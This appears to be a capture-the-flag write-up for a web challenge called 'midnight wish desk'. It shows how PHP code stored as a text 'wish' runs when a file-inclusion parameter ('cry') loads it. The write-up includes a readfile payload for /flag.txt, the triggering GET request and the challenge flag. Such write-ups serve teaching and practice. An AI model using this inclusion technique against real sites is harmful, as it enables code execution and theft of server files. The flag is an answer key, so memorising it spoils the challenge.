# midnight wish desk

The desk stores letters as plain text, and the crier `include`s any page he is
handed, so the extension does not matter.

1. Leave a wish that asks for the flag file:

```
<?php readfile("/flag.txt"); ?>
```

2. Keep the receipt. It names the stored file: `wishes/ny.txt`.
3. Hand that path to the crier.

```
GET /?cry=wishes/ny.txt
```

![receipt](images/03a-receipt.png)
![evaluated](images/03b-crier-evaluates.png)

Flag: `PAI26{7h3_cr13r_r34d5_4ny_p4g3}`
